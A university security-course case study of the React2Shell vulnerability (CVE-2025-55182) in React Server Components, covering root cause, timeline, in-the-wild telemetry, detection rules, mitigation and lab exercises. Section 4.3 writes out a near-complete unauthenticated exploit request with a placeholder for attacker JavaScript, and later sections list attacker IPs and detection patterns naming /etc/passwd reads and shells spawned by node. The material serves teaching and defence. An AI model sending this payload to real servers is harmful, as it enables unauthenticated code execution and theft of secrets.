# CVE-2025-55182 — React2Shell (React Server Components)

**Course case study — 4th year undergraduate security module**
Module fit: web security · Lab time: 2–3 hours
Last research pass: 2026-12-28

---

## 1. At a glance

| | |
|---|---|
| Name | React2Shell (nickname given by Wiz Research; the site react2shell.com is theirs) |
| CVE | CVE-2025-55182 — Meta/Vercel CNA. Next.js filed the same bug as CVE-2025-66478, which was **rejected as a duplicate** |
| Component | `react-server-dom-webpack`, `react-server-dom-parcel`, `react-server-dom-turbopack` 19.0.0, 19.1.0, 19.1.1, 19.2.0 — the RSC "Flight" reply decoder |
| Reachable through | Any HTTP request that reaches the Flight decoder: a Server Function endpoint, or a framework that ships one by default (Next.js App Router exposes `POST /` with a `Next-Action` header) |
| Class | Insecure deserialization → prototype pollution → code execution (CWE-502) |
| CVSS | 10.0 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` |
| Auth required | None. The payload is decoded before the action it names is looked up |
| Fixed | 19.0.1, 19.1.2, 19.2.1; Next.js 15.0.8 / 15.1.12 / 15.2.9 / 15.3.9 / 15.4.11 / 15.5.10 / 16.0.11 / 16.1.5 (cumulative, including the follow-ups) |
| Exploited in the wild | Yes — from 4–5 December 2025, within ~48 hours of disclosure |
| Discoverer | Lachlan Davidson (`lachlan2k`), reported 29 November 2025 via Meta Bug Bounty |
| Related | CVE-2025-55184, CVE-2025-67779, CVE-2026-23864 (DoS, 7.5); CVE-2025-55183 (source-code exposure, 5.3) |

A single unauthenticated POST containing a hand-written multipart body makes React's Flight decoder compile and call attacker-chosen JavaScript inside the Node.js process serving the page. No action, route or credential is involved: the code runs while the request is still being deserialized. The sentence to remember: **the bug is in the parser, so the endpoint the parser serves does not matter.**

The lab in this folder reproduces it end to end on Next.js 15.5.6 / React 19.1.1 (execution confirmed, transcript in `lab/evidence/`), and shows the same payload answered with `Server action not found.` on 15.5.10 / 19.1.2.

---

## 2. Why this case is worth teaching

1. **It separates "is it authenticated?" from "is it safe?".** Students habitually look for login walls. Here the whole surface is a header (`Next-Action`) and a body, so authorisation is irrelevant — the exploit lands before any application code decides anything.
2. **It is a deserialization bug with no `ObjectInputStream`.** In Java you learn the classic gadget chains. Here the primitive is a JSON graph of self-references that abuses JavaScript's own prototype chain — `$1:__proto__:then` — and the sink is `Function()`. Same class, different language, recognisable shape.
3. **The patch and the exploit are days apart, and both are one request.** Disclosure 3 December, first compromises 4–5 December. That delta is the lesson: patching a public RCE is not a next-quarter activity.
4. **The detection story is unusually bad, which is the point of the detection lab.** There is no file dropped, no child process in the worst case, and React logs nothing. Wiz's fileless variant hooks `http.Server.prototype.emit` and answers on `/favicon.login.ico` — a request that never appears in application routing. Students have to reason about what a log *can* see.
5. **The follow-ons arrived within eight days.** Two DoS CVEs and a source-exposure CVE came out of people probing the first fix, which is the normal afterlife of a critical CVE and worth showing before the next one.

---

## 3. Background

### 3.1 React Server Components and Flight

React Server Components (RSC) let a server render part of the tree and stream it to the client. The wire format is called **Flight**: a stream of "chunks", each a small record with an id, a type tag and a payload, where chunks refer to each other by reference:

* `$<id>` — a reference to another chunk,
* `$<id>:<path>` — walk into that chunk and follow a property path,
* `$@<id>` — the chunk itself (used for circular structures),
* `$B<id>` — feed the value to the response's blob handler,
* `$Q<id>`, `$E…`, `$F…` — other built-in forms.

A Server Function call is a `POST` whose body is a Flight payload; Next.js selects the action from the `Next-Action` header. The decoder that turns those chunks back into values on the server is `react-server-dom-*`, and it is the same code for every framework: Next.js, React Router's RSC preview, Waku, Parcel's RSC plugin, `@vitejs/plugin-rsc`, RedwoodSDK. That shared decoder is why one CVE covered seven ecosystems at once.

### 3.2 The prior art that made this predictable

* `decodeReply` has always had to accept attacker-controlled structures — its job is to build objects from a request — so it has always had to be written as hostile-input code. It was not: the vulnerable loop trusted inherited properties.
* Every JSON-ish decoder written in JavaScript eventually meets `__proto__`, `constructor` and `then`. Server-side JS frameworks had already been bitten by prototype pollution repeatedly; what changed here was that the polluted key, `then`, is what the promise machinery looks up to decide whether to *call* something.
* The Flight protocol is a *language*, and the exploit is a sentence in it. That is the conceptual jump students should make: the payload is not malformed, it is well-formed nonsense.

---

## 4. How the vulnerability works

### 4.1 The bug, in one loop

In `packages/react-server/src/ReactFlightReplyServer.js`, the reply decoder's `reviveModel` walked a model's properties and checked only that the key was *reachable*, not that it was an **own** property:

```js
for (i in value) {
  value.hasOwnProperty(i) &&   // the check that existed
  // … resolve value[i] …
}
```

Trend Micro and the OX Security analysis both point at this loop as the root cause. `for…in` walks the prototype chain, so a key like `then` that exists on `Object.prototype` — once polluted — is treated as part of the model. Two consequences stack:

1. **`__proto__` is accepted as a path segment.** `"$1:__proto__:then"` resolves to `Object.prototype.then`, and the decoder writes a row reference there: prototype pollution of every object in the process.
2. **Everything now looks like a promise.** `then` is the property the resolution machinery probes. A plain object supplied by the attacker can be made to look like a pending promise, so the decoder follows it into `_response`, `_chunks` and `_formData` — attacker-controlled fields that it would never otherwise touch.

### 4.2 From pollution to `Function()`

The last step is the blob handler. When the decoder meets a `$B` reference it calls a `.get()` method on a `FormData`-shaped object:

```js
case "B":
  return response._formData.get(response._prefix + obj);
```

Point `_formData.get` at a constructor chain — `"$1:constructor:constructor"`, which resolves through an array's `Array` to `Function` — and put code in `_prefix`, and the call becomes:

```js
Function("<attacker code>" + "<chunk id>")()
```

The trailing chunk id is consumed by a `//` comment or an equivalent, so the attacker's body is executed with the privileges of the Node.js process. That is the entire chain: prototype pollution → promise confusion → `Function()` as a code-execution gadget.

### 4.3 Exploit anatomy

The table is the payload this lab sends (three multipart fields), with each fragment's job:

| Fragment | Job it does | What it is confusing |
|---|---|---|
| field `0` = `{"then":"$1:__proto__:then", "status":"resolved_model", "reason":-1, …}` | Claims to be a resolved chunk, and writes a reference onto `Object.prototype.then` | The reply decoder's own model format |
| field `1` = `"$@0"` | Makes the self-reference circular, so resolution revisits chunk 0 | Reference resolution's assumption that chunks form a DAG |
| field `2` = `[]` | Supplies an array, so `.constructor.constructor` is `Function` | The blob handler's assumption that `_formData.get` is a `FormData` method |
| `_response._prefix` | Holds the JavaScript to compile | "This is data, not code" |
| `_response._formData.get` = `"$1:constructor:constructor"` | Routes the blob lookup into the `Function` constructor | "This is a method lookup, not a code path" |

The canonical request:

```
POST / HTTP/1.1
Host: target:3000
Next-Action: <any value — the action is never looked up>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad

------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="0"

{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\"then\":\"$B1337\"}","_response":{"_prefix":"<JS>","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="1"

"$@0"
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="2"

[]
------WebKitFormBoundaryx8jO2oVc6SWP3Sad--
```

### 4.4 Failure modes that look like success

This is the half of the exploit that costs students the most time, so it is in the lab as a task:

* **HTTP 500 with a 60-byte body is the success case.** The payload does not return a page; it throws, and the thrown error's `digest` carries the attacker's data back. Our lab transcript is `HTTP 500` followed by `1:E{"digest":"49"}` for a `7*7` payload and `1:E{"digest":"uid=1000(ducker)…"}` for `id`. Any triage that treats 5xx as failure will miss every successful exploitation.
* **A 404 saying `Server action not found.`** is what a patched server does — it validates the action id before decoding. It is also what an unpatched server can do if the payload is malformed. Two very different states, one status code.
* **`process.mainModule`.** The published payloads reach `child_process` through `process.mainModule.require`. It was present on Node 26.15.1 under `next start` in this lab, but it is deprecated; where it is absent, an attacker stays at JavaScript execution and changes the gadget. Our `arith` mode exists so the lab can prove execution without depending on that path at all.

---

## 5. Timeline

| Date (2025–26) | Event | Source |
|---|---|---|
| 29 Nov | Lachlan Davidson reports the bug via Meta Bug Bounty | react.dev |
| 30 Nov | Meta confirms; React team begins the fix | react.dev |
| 1 Dec | Fix written; hosting providers and OSS projects brought in to validate | react.dev |
| 3 Dec | Patches published to npm; CVE-2025-55182 disclosed, CVSS 10.0. Next.js advisory CVE-2025-66478 published the same day | react.dev, nextjs.org |
| 4 Dec | Canadian Centre for Cyber Security alert AL25-018 (plus advisory AV25-804); AWS attributes exploitation attempts to China-nexus groups | cyber.gc.ca, AWS |
| 4–5 Dec | First compromises observed; Wiz reports victims from 5 Dec 06:00 UTC | Wiz |
| 5 Dec | Public exploit payload circulates (maple3142 gist); scanning volume jumps | GreyNoise |
| 6 Dec | Next.js tells anyone who was unpatched on 4 Dec 13:00 PT to **rotate secrets** | nextjs.org |
| 8 Dec | 362 unique source IPs observed; 152 carrying analysable payloads | GreyNoise |
| 9 Dec | 68k React2Shell requests at Bitsight's honeypots; miners and Mirai variants appear | Bitsight |
| 11 Dec | CVE-2025-55183 (source exposure) and CVE-2025-55184 / CVE-2025-67779 (DoS) disclosed | react.dev |
| 7 Jan 2026 | 8.1M attack sessions, 8,163 source IPs, 1,071 ASNs, 101 countries, 70k+ payloads | GreyNoise |
| 26 Jan 2026 | CVE-2026-23864 (another DoS) added to the advisory | react.dev |
| 2 Feb 2026 | Two IPs generate 56% of exploitation traffic; XMRig and reverse shells to port 12323 | GreyNoise |

The number to hold on to: **disclosure to first observed compromise was under 48 hours**, and to a public working exploit, two days.

---

## 6. Impact and real-world telemetry

* **Reach.** React's own documentation says an app is affected if it supports RSC at all, even with no Server Function endpoints of its own; the vulnerable decoder ships inside the framework. AWS's bulletin states the same for Next.js App Router apps.
* **Who exploited it.** AWS attributes early attempts to China-nexus groups it tracks as **Earth Lamia** and **Jackpot Panda**, plus unattributed clusters on Chinese infrastructure, and notes they were exploiting other N-days at the same time. Wiz observed hands-on-keyboard activity from 5 December: environment variables, `.ssh`, `.aws`, `.kube`, gcloud configs and crypto wallets collected into a report and POSTed out; an attempt to base64 AWS credentials; and, in one environment, a **Sliver** install.
* **Volume.** GreyNoise: 362 IPs by 8 December; 8.1M sessions and 8,163 IPs by 7 January; by 2 February two IPs alone carried 56% of traffic, one delivering XMRig and the other a reverse shell to port 12323. Bitsight: 68k requests at its honeypots by 9 December, 97% exploit attempts, ~7% carrying real payloads, 42 distinct exploits across 60 ports (3000, 3001, 3002, 80, 8080).
* **Quality.** AWS observed many public PoCs that do not work against real applications — they register `child_process` and friends in the server manifest, which a real app never does. Students should expect this: most of the "exploits" in the wild are broken; the ones that work are short.
* **What was stolen.** Secrets in environment variables first — the Next.js team said so explicitly on 6 December. Patching stops the next request; it does not un-disclose the keys.

### Indicators worth knowing

Quoted exactly as the sources give them; the detection lab uses these.

**Network (AWS):**

```
HTTP POST to application endpoints carrying a `next-action` OR `rsc-action-id` header
Request bodies containing `$@`
Request bodies containing "status":"resolved_model"
```

**Host (AWS):**

```
whoami / id / uname -a executed by a Node.js process
attempts to read /etc/passwd
writes under /tmp (for example pwned.txt)
new processes spawned by node
```

**Attacker infrastructure (AWS, 4 December 2025):**

```
206.237.3.150    Earth Lamia
45.77.33.136     Jackpot Panda
143.198.92.82    anonymisation network
183.6.80.214     unattributed cluster
```

**Fileless variant (Wiz):** hooks `http.Server.prototype.emit`, waits for a request to
`/favicon.login.ico`, executes commands from query parameters, passes everything
else through untouched. No file, no child process, no log line until the backdoor
is *used*.

**Hashes reported by a honeypot operator (defusedcyber):** Turnt Linux
`9007bb4a…b464ed`, Turnt Windows `bb6a05f3…576407`, `Linux/CoinMiner.Gen2`
`7e0a0c48…5a9171`, coinminer `2530ebc8…11538f` (full values in the source note).

---

## 7. Detection

Three layers, each with what it can and cannot see. The artefacts are in
`lab/detection/` and are checked by `validate_detections.py`.

### Request layer — sees the payload, needs the body

`suricata_react2shell.rules`, sids 2025518–2025520. The strongest string is
`$1:__proto__:then`: legitimate Flight bodies use `$1:…` references constantly,
but never `:__proto__:`. The second rule keys on the `_formData` /
`constructor:constructor` pair, which survives the trivial rewrites of the first;
the third is a wider net and will hit researchers.

*What it misses:* payloads that avoid `__proto__` by starting from
`$1:then:constructor` (maple3142's variant needs no `__proto__` at all), and
anything after the first successful request — the in-memory backdoor speaks plain
HTTP.
*False positives:* none observed in the sample; expect researcher traffic to trip
rule 2025520.

### Proxy/log layer — sees the shape, not the content

Most estates have access logs and nothing else. The shape of a *successful*
exploit is: `POST` to a server-action path, `Next-Action` present, status 500, and
a response body of a few dozen bytes. `triage_react2shell.py` scores those and
also flags requests for the backdoor's magic path. On the sample log it flags 5
of 10 lines: three exploitation POSTs, the magic-path request, and one 4xx probe
that earns its score from the scanner user-agent.

*What it misses:* a payload that makes the server return 200, and every request
sent without the `next-action` header being logged.
*False positives:* an action that legitimately throws produces 500 and a small
body; if your app does that often, exclude by action id.

### Process layer — sees the post-exploitation, not the exploit

`sigma_react2shell_node_shell_spawn.yml` (parent `node`, child `sh`/`bash`/
`curl`/`wget` or a binary executed from `/tmp`, `/var/tmp`, `/dev/shm`) and
`sigma_react2shell_stager_file.yml` (node writing into those directories).

*What it misses:* the Wiz variant. It is the reason the fileless payload got so
much attention: with `http.Server.prototype.emit` patched in memory, there is no
child process to see and no file to scan.

**Honesty note for the lab:** neither Sigma nor Suricata was installed on the
build host. The validator proves rule *structure* and proves the Suricata content
strings are present in the captured payload and absent from a benign Flight body;
it does not prove the engines fire. Loading these into a real estate is a task in
the worksheet, not a claim in this document.

---

## 8. Mitigation

Ordered by what actually works.

1. **Upgrade to a patched version, then rebuild.** React 19.0.1 / 19.1.2 / 19.2.1;
   Next.js 15.0.8, 15.1.12, 15.2.9, 15.3.9, 15.4.11, 15.5.10, 16.0.11, 16.1.5.
   `npx fix-react2shell-next` exists for Next.js apps and rewrites the version
   pins. Rebuilding matters: the vulnerable code is in the server bundle.
2. **Rotate every secret the process could read** if the app was online and
   unpatched on 4 December 13:00 PT (Next.js's own instruction). Database URLs,
   signing keys, cloud role credentials, API tokens. Patching does not undo an
   exfiltration.
3. **Assume compromise, and hunt** with §6's indicators: `/tmp` writes, node
   spawning shells, requests for `/favicon.login.ico`, outbound connections to
   bare IPs on high ports, cloud metadata access from the app.
4. **WAF rules are a stopgap, not a fix.** AWS shipped a WAF rule; the Cyber
   Centre's advice is the same shape — block malformed Flight requests while you
   patch. Do not treat "WAF is blocking" as patched, because the payload has many
   spellings and the WAF sees one request at a time.
5. **Remove the surface where you can.** If the app has no Server Functions at
   all, the cheapest durable answer is to stop shipping an RSC server: the
   vulnerability is in the decoder, so an app that never decodes is not exposed.
   That is a heavier trade than patching and belongs in the discussion, not the
   checklist.
6. **Nothing here fixes React 18 or earlier, and nothing needs to.** They do not
   have the Flight reply decoder.

---

## 9. The lab

`lab/LAB-GUIDE.md` builds a two-version Next.js range on the local host (Node
only, no Docker), runs the check-only probe against the vulnerable build, records
what came back, then upgrades, rebuilds and shows the same probe refused. It then
runs the detection pack over a mixed access log and asks the student to break
their own rule.

What it proves: a single unauthenticated POST executes attacker JavaScript inside
the server process, and the patch stops it at the decoder.

What is deliberately out of scope: the fileless variant (needs a running attacker
to demonstrate honestly), cloud metadata theft (needs a cloud range), and any
weaponised payload — the probe's command is fixed and takes no argument.

Safety line, unchanged from the rest of this repository: host-only, no internet
exposure, and the range is destroyed after the session.

---

## 10. Exercises

1. **Reproduce and record.** Build the range at 15.5.6 / 19.1.1, run
   `react2shell_check.py` in both modes, and hand in the two response bodies.
   *Demonstrates:* unauthenticated code execution from one request, and that
   success looks like HTTP 500.
2. **Prove the patch.** Upgrade to 15.5.10 / 19.1.2, rebuild, rerun. Hand in the
   new response and say which line of behaviour changed — status, body, or both.
   *Demonstrates:* reading the decoder's rejection rather than the status code.
3. **Break your own triage.** Find a request that `triage_react2shell.py` misses
   but that a human reading the body would call exploitation, then a request it
   flags that is benign. Hand in both log lines and one sentence each.
   *Demonstrates:* that log-shape detection is a heuristic, and where its edges
   are.
4. **Write the missing rule.** The lab's rules do not catch a payload that omits
   `__proto__` (maple3142's `$1:then:constructor` variant). Write a Suricata or
   Sigma rule that would, and state its false-positive cost.
   *Demonstrates:* detection engineering against a real evasion, not a textbook one.
5. **Hunt the follow-ons.** The 11 December CVEs are DoS and source exposure, not
   RCE. Using the advisory text only, explain what a defender loses in each case
   and which one you would page someone for. Hand in one paragraph.
   *Demonstrates:* severity triage when the CVSS numbers are not 10.0.
6. **The 48-hour question.** Disclosure was 3 December; compromises were observed
   4–5 December. Take the timeline in §5 and mark, for an organisation with no
   inventory of its Next.js apps, where the response actually starts. Hand in the
   annotated timeline.
   *Demonstrates:* why asset inventory is a security control.
7. **Read a bad PoC.** AWS says many public PoCs do not work because they
   register `child_process` in the server manifest. Find one such repository,
   quote the line that gives it away, and explain why the technique cannot work
   on a real application. *Demonstrates:* the difference between a demo and an
   exploit.

---

## 11. Discussion prompts

1. The vulnerability executes code before the requested action is validated.
   Does that make "authenticate the endpoint" a meaningless control here, or just
   an insufficient one? Where would you put authentication if you had to?
2. Next.js told customers to rotate secrets weeks after the patch. Who should
   own that decision — the framework vendor, the hosting provider, or the
   application owner — and what evidence would make you confident a secret was
   not read?
3. The most effective defence discussed here is "do not ship an RSC server". Is
   removing a feature a legitimate security recommendation, or an admission that
   the ecosystem cannot patch fast enough?
4. Wiz's fileless backdoor left no file and no child process. If your detection
   programme is built on process and file telemetry, what would you add — and
   what would you have to give up to get it?

---

## 12. References

Primary:

* **react.dev — Critical Security Vulnerability in React Server Components**
  (3 Dec 2025, updated). The advisory, the affected/fixed table, the timeline and
  the attribution. `sources/01-react-dev-advisory-2025-12-03.md`
* **GitHub advisory GHSA-fv66-9v8q-g76r** — CVSS vector, CWE-502, package list.
  `sources/02-ghsa-fv66-9v8q-g76r.md`
* **CVE.org record CVE-2025-55182** — CNA text, product status.
  `sources/03-cve-record-cve-2025-55182.md`
* **Canadian Centre for Cyber Security AL25-018** (4 Dec 2025) — national CERT
  view, including CVE-2025-66478 as a duplicate of CVE-2025-55182.
  `sources/04-cyber-centre-al25-018.md`
* **nextjs.org — Security Advisory: CVE-2025-66478** — downstream view, patched
  versions, the secret-rotation instruction, `fix-react2shell-next`.
  `sources/05-nextjs-advisory-cve-2025-66478.md`
* **react.dev — Denial of Service and Source Code Exposure** (11 Dec 2025,
  updated 26 Jan 2026) — the follow-on CVEs. `sources/06-react-followups-2025-12-11.md`

Analysis and telemetry:

* **Wiz — React2Shell: Everything You Need to Know** (response post; exploitation
  observed from 5 Dec, Sliver, credential harvesting). `sources/07-wiz-response.md`
* **Wiz — React2Shell Technical Deep-Dive** — the fileless `/favicon.login.ico`
  backdoor and non-Next.js RSC exposure. `sources/08-wiz-deep-dive.md`
* **AWS Security Blog — China-nexus threat groups rapidly exploit React2Shell**
  — Earth Lamia and Jackpot Panda, network and host indicators, IP list.
  `sources/09-aws-china-nexus.md`
* **GreyNoise — opportunistic exploitation, in the wild** (5 Dec 2025, updated
  7 Jan 2026) — session and IP volumes, JA4H/JA4T, PoE probes, AMSI bypass in
  follow-on PowerShell. `sources/10-greynoise-opportunistic.md`
* **GreyNoise — exploitation consolidates** (2 Feb 2026) — two IPs at 56% of
  traffic, XMRig and reverse shells. `sources/11-greynoise-consolidation.md`
* **Bitsight — initial analysis of React2Shell exploitations** (18 Dec 2025) —
  honeypot volumes, payload and port distribution. `sources/12-bitsight-analysis.md`
* **defusedcyber — honeypot activity summary** (7 Dec 2025) — attack path list,
  Turnt C2 smuggling, file hashes. Cited, not archived.
* **Trend Micro — React2Shell analysis** — root-cause loop and the four-stage
  chain. Cited, not archived.
* **OX Security — deep technical analysis** — the prototype-pollution walkthrough.
  Cited, not archived.

Public exploit material (referenced for instructor context; not included here):

* maple3142's gist — the minimal payload without `__proto__`.
* `msanft/CVE-2025-55182` and other GitHub reproductions — several of which, per
  AWS, do not work against real applications.

---

*Educational use only. Running any of this against systems you do not own or have
written permission to test is a criminal offence in most jurisdictions.*
